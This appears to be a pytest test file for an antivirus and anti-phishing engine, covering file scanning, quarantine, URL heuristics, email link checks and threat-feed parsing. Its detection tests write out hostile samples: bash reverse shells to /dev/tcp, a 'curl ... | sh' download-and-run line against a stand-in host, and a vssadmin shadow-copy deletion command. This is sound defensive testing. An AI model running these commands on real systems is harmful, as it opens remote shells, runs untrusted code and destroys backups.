import hashlib
import os
import zipfile

import pytest


@pytest.fixture()
def engine(tmp_path, monkeypatch):
    monkeypatch.setenv("OPENGUARD_HOME", str(tmp_path / "data"))
    from openguard.config import Config
    from openguard.engine import Engine
    eng = Engine(Config())
    eng.desktop_notifications = False
    yield eng
    eng.stop()


def test_custom_hash_signature_detected(engine, tmp_path):
    sample = tmp_path / "sample.bin"
    sample.write_bytes(os.urandom(2048))
    digest = hashlib.sha256(sample.read_bytes()).hexdigest()
    engine.intel.replace_source("hashes", "test", [(digest, "Test.Malware")])
    result = engine.scanner.scan_file(sample)
    assert result.verdict == "malicious"
    assert any("Test.Malware" in d for d in result.detections)


def test_eicar_hash_known(engine):
    from openguard.intel import EICAR_MD5
    assert "EICAR" in engine.intel.lookup_hash(EICAR_MD5)


def test_clean_file(engine, tmp_path):
    f = tmp_path / "notas.txt"
    f.write_text("Lista de la compra: pan, leche, huevos\n")
    assert engine.scanner.scan_file(f).verdict == "clean"


def test_reverse_shell_script(engine, tmp_path):
    f = tmp_path / "x.sh"
    f.write_text("#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n")
    assert engine.scanner.scan_file(f).verdict == "malicious"


def test_double_extension_masquerade(engine, tmp_path):
    f = tmp_path / "factura.pdf.exe"
    f.write_bytes(b"MZ" + b"\x00" * 200)
    result = engine.scanner.scan_file(f)
    assert result.is_threat
    assert any("doble extensión" in d for d in result.detections)


def test_archive_member_detected(engine, tmp_path):
    archive = tmp_path / "pack.zip"
    with zipfile.ZipFile(archive, "w") as zf:
        zf.writestr("run.sh", "curl http://evil.example/x.sh | sh\nbash -i >& /dev/tcp/1.2.3.4/9001 0>&1\n")
    result = engine.scanner.scan_file(archive)
    assert result.verdict == "malicious"
    assert any("run.sh" in d for d in result.detections)


def test_quarantine_roundtrip(engine, tmp_path):
    f = tmp_path / "bad.bin"
    content = os.urandom(5000)
    f.write_bytes(content)
    qid = engine.quarantine.add(f, "prueba")
    assert not f.exists()
    stored = next((tmp_path / "data" / "quarantine").glob("*.qbin")).read_bytes()
    assert stored != content
    engine.quarantine.restore(qid)
    assert f.read_bytes() == content
    assert engine.quarantine.list() == []


@pytest.mark.parametrize("url,expected", [
    ("https://www.paypal.com/signin", "safe"),
    ("https://accounts.google.com/", "safe"),
    ("http://paypa1-secure-login.xyz/verify/account", "malicious"),
    ("https://xn--pple-43d.com/login", "malicious"),
    ("https://bbva-clientes-verificar.com/acceso", "suspicious"),
    ("javascript:alert(1)", "malicious"),
])
def test_url_heuristics(engine, url, expected):
    assert engine.url_checker.check(url).verdict == expected


def test_url_blocklists(engine):
    engine.intel.replace_source("domains", "test", [("evil-phish.example", "phishing")])
    engine.intel.replace_source("urls", "test", [("bad.example.org/payload", "malware")])
    assert engine.url_checker.check("https://login.evil-phish.example/x").verdict == "malicious"
    assert engine.url_checker.check("http://bad.example.org/payload").verdict == "malicious"


def test_popular_domain_not_blocked_entirely(engine):
    engine.intel.replace_source("domains", "test", [("github.com", "phishing")])
    assert engine.url_checker.check("https://github.com/python/cpython").verdict == "safe"


def test_ip_lists_with_networks(engine):
    engine.intel.replace_source("ips", "test", [("203.0.113.0/24", "drop"), ("198.51.100.7", "c2")])
    engine.intel.reload()
    assert engine.intel.lookup_ip("203.0.113.55")[1] == "drop"
    assert engine.intel.lookup_ip("198.51.100.7")[1] == "c2"
    assert engine.intel.lookup_ip("8.8.8.8") is None


def test_link_extraction_detects_mismatch(engine, tmp_path):
    eml = tmp_path / "correo.eml"
    eml.write_text(
        "From: banco@example.com\nSubject: Aviso\nMIME-Version: 1.0\nContent-Type: text/html; charset=utf-8\n\n"
        '<html><body><a href="http://secure-update.top/login">https://www.bbva.es</a></body></html>\n')
    from openguard.links import extract_links
    links = extract_links(eml)
    assert links and links[0].text == "https://www.bbva.es"
    report = engine.url_checker.check(links[0].url, links[0].text)
    assert report.verdict in ("suspicious", "malicious")
    assert any("texto del enlace" in r for r in report.reasons)


def test_alert_dedup_and_storage(engine):
    from openguard.events import Alert, Severity
    a = Alert("file", Severity.HIGH, "x", target={"path": "/tmp/a"})
    b = Alert("file", Severity.HIGH, "x", target={"path": "/tmp/a"})
    assert engine.publish(a) is True
    assert engine.publish(b) is False
    assert engine.db.get_alert(a.id).title == "x"


def test_integrity_detects_change(engine, tmp_path):
    watched = tmp_path / "hosts"
    watched.write_text("127.0.0.1 localhost\n")
    engine.config.set("integrity.paths", [str(watched)])
    from openguard.monitors.integrity import IntegrityMonitor
    received = []
    engine.bus.subscribe(received.append)
    mon = IntegrityMonitor(engine)
    mon.setup()
    watched.write_text("127.0.0.1 localhost\n6.6.6.6 www.mibanco.es\n")
    mon.tick()
    assert any("hosts" in a.title for a in received)


def test_ransomware_cmdline_rule():
    from openguard.monitors.process import CMDLINE_RULES
    from openguard.events import Severity
    cmd = "vssadmin.exe delete shadows /all /quiet"
    hits = [sev for pattern, sev, _ in CMDLINE_RULES if pattern.search(cmd)]
    assert Severity.CRITICAL in hits


def test_feed_parsers():
    from openguard.updater import Feed, parse_feed
    ips = list(parse_feed(Feed("t", "", "ips", "drop"), b"; comment\n1.10.16.0/20 ; SBL1\n8.8.8.8\nbad\n"))
    assert ips == [("1.10.16.0/20", "drop"), ("8.8.8.8", "drop")]
    doms = list(parse_feed(Feed("t", "", "domains", "phishing"), b"# x\n0.0.0.0 evil.com\nphish.example.org\n"))
    assert doms == [("evil.com", "phishing"), ("phish.example.org", "phishing")]
